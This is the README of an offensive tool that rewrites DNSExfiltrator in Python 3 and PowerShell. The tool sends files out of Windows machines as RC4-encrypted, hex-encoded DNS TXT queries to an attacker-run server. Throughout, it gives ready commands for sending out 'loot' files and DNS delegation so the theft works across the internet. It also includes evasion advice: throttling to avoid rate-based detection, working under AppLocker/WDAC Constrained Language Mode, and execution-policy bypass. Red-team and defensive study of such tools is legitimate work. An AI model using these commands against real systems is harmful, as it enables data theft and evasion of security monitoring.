# dns-exfiltrator

Python 3 + PowerShell rewrite of [Arno0x/DNSExfiltrator](https://github.com/Arno0x/DNSExfiltrator).

Exfiltrates files over DNS TXT queries. Same wire protocol and parameters as the original — the Python 3 server accepts connections from both this client and the original Arno0x client.

> **For authorised red team and penetration testing use only.**

---

## What changed from the original

| | Original | This rewrite |
|---|---|---|
| Server | Python 2, requires `dnslib` | Python 3, stdlib only |
| Client | Embedded .NET assembly via `[Reflection.Assembly]::Load` | Pure PowerShell + `nslookup.exe` |
| CLM | Blocked | Works in Constrained Language Mode |
| Encoding | Base64URL / Base32 | Hex (case-safe, no padding) |

---

## Files

| File | Description |
|---|---|
| `dnsexfiltrator.py` | Server — runs on Kali / Linux |
| `Invoke-DNSExfiltrator.ps1` | Client — runs on Windows |

---

## Prerequisites

**Server (Kali / Linux)**

- Python 3.6+
- Root / sudo (binds UDP port 53)
- No `pip install` required

**Client (Windows)**

- PowerShell 5.1 (Windows 10/11, Server 2016+) or PowerShell 7+
- `nslookup.exe` (built into Windows)
- No modules, assemblies, or package managers needed
- Works under AppLocker / WDAC Constrained Language Mode

---

## Quick start

### 1. Start the server

```bash
sudo python3 dnsexfiltrator.py -d mydomain.com -p password
```

```
[*] DNS server listening on port 53
[*] Domain: mydomain.com
[*] Password: password
[*] Waiting for queries...
```

### 2. Run the client

```powershell
Import-Module .\Invoke-DNSExfiltrator.ps1
Invoke-DNSExfiltrator -i C:\path\to\file.txt -d mydomain.com -p password -s <server-ip>
```

### 3. Retrieve the file

```bash
unzip file.txt.zip
```

---

## Parameters

### Server (`dnsexfiltrator.py`)

| Flag | Required | Description |
|---|---|---|
| `-d` / `--domain` | Yes | Domain name for DNS requests |
| `-p` / `--password` | Yes | Password to decrypt exfiltrated data |

### Client (`Invoke-DNSExfiltrator.ps1`)

| Parameter | Alias | Required | Default | Description |
|---|---|---|---|---|
| `-i` | `-InputFile` | Yes | — | File to exfiltrate |
| `-d` | `-DomainName` | Yes | — | Domain name (must match server) |
| `-p` | `-Password` | Yes | — | Encryption password (must match server) |
| `-s` | `-DNSServer` | No | System DNS | DNS server IP to send queries to |
| `-t` | `-ThrottleTime` | No | `0` | Milliseconds between requests |
| `-r` | `-RequestMaxSize` | No | `255` | Max DNS request size in bytes |
| `-l` | `-LabelMaxSize` | No | `63` | Max label length in chars (max 63) |

---

## Examples

**Direct to server IP (lab / internal network)**

```bash
# Kali
sudo python3 dnsexfiltrator.py -d mydomain.com -p password
```

```powershell
# Windows
Invoke-DNSExfiltrator -i C:\data\loot.txt -d mydomain.com -p password -s 192.168.46.134
```

**With throttling (avoid rate-based detection)**

```powershell
Invoke-DNSExfiltrator -i C:\data\loot.txt -d mydomain.com -p password -s 192.168.46.134 -t 500
```

**Smaller labels (strict resolvers)**

```powershell
Invoke-DNSExfiltrator -i C:\data\loot.txt -d mydomain.com -p password -s 192.168.46.134 -l 40
```

**Over the internet (no `-s`, queries go through system resolver)**

```powershell
Invoke-DNSExfiltrator -i C:\data\loot.txt -d exfil.yourdomain.com -p password
```

---

## DNS setup for internet use

For exfiltration over the internet, DNS must delegate your subdomain to your server:

```
exfil.yourdomain.com.  NS  ns1.yourdomain.com.
ns1.yourdomain.com.    A   <YOUR_SERVER_PUBLIC_IP>
```

Then omit `-s` on the client — the system resolver will recursively forward queries to your server.

For lab/internal testing, skip this and use `-s <server-ip>` to send directly.

---

## How it works

```
Client                                          Server
  |                                               |
  |  1. Read file                                 |
  |  2. Compress (Compress-Archive / zip)         |
  |  3. RC4 encrypt with password                 |
  |  4. Hex-encode encrypted bytes                |
  |  5. Split into DNS-label-sized chunks         |
  |                                               |
  |-- INIT.<hex("filename|chunks")>.<domain> ---->|
  |-- 0.<hex_chunk_0>.<domain> ------------------>|
  |-- 1.<hex_chunk_1>.<domain> ------------------>|
  |-- ...                                         |
  |-- N.<hex_chunk_N>.<domain> ------------------>|
  |                                               |
  |                          6. Reassemble chunks |
  |                          7. Hex-decode        |
  |                          8. RC4 decrypt       |
  |                          9. Write .zip        |
```

All queries are DNS TXT records. The server ACKs each chunk so `nslookup.exe` does not hang or retry.

---

## Constrained Language Mode

The original client embeds a .NET DLL and loads it with `[Reflection.Assembly]::Load` — the first thing CLM blocks. This rewrite removes every .NET dependency:

| Feature | Original | This rewrite |
|---|---|---|
| Core engine | Embedded .NET DLL | Pure PowerShell |
| File read | `[IO.File]::ReadAllBytes` | `Get-Content -Encoding Byte` |
| Compression | `[IO.Compression.ZipArchive]` | `Compress-Archive` |
| Encryption | RC4 via .NET classes | RC4 via `-bxor` loop |
| Encoding | Base64URL / Base32 | Hex via `'{0:x2}' -f` |
| DNS queries | P/Invoke `dnsapi.dll` | `nslookup.exe` |

---

## Troubleshooting

**`OSError: [Errno 98] Address already in use` on the server**

Port 53 is in use (usually `systemd-resolved`):

```bash
sudo systemctl stop systemd-resolved
sudo python3 dnsexfiltrator.py -d mydomain.com -p password
```

**Client script blocked by execution policy**

```powershell
powershell -ExecutionPolicy Bypass
. .\Invoke-DNSExfiltrator.ps1
Invoke-DNSExfiltrator -i C:\data\file.txt -d mydomain.com -p password -s 192.168.46.134
```

**Queries time out / no server output**

```bash
# Check port 53 is open
sudo ss -ulnp | grep :53

# Test a manual query
nslookup -type=TXT test.mydomain.com 192.168.46.134
```

**Transfer stalls mid-way**

The server has a 30-second idle timeout — it saves whatever chunks it received and resets. Add throttle on the client (`-t 50` or higher) to reduce UDP packet loss on slow links.

**Wrong password**

RC4 does not error on a wrong key. The `.zip` will be written but corrupt. `unzip` will report a CRC error — this confirms encryption is working.

---

## Differences from the original

**Removed:**

- `-b32` Base32 encoding — hex is case-insensitive by design, so the case-mangling problem Base32 was solving does not apply
- `-h` DNS-over-HTTPS — requires HTTP client classes unavailable in CLM
- C# executable (`dnsExfiltrator.exe`) and JScript (`dnsExfiltrator.js`) wrappers

**Kept identical:**

- Server parameters: `-d <domain> -p <password>`
- Client parameters: `-i`, `-d`, `-p`, `-s`, `-t`, `-r`, `-l`
- Protocol flow: INIT → numbered chunks → reassemble → decrypt → write zip
- RC4 encryption with the same password on both sides
- Server is backward-compatible with the original Arno0x client (Base32 / Base64URL)

---

## Legal

For use only on systems you own or have explicit written authorisation to test. Unauthorised interception or exfiltration of data is illegal. The authors accept no liability for misuse.
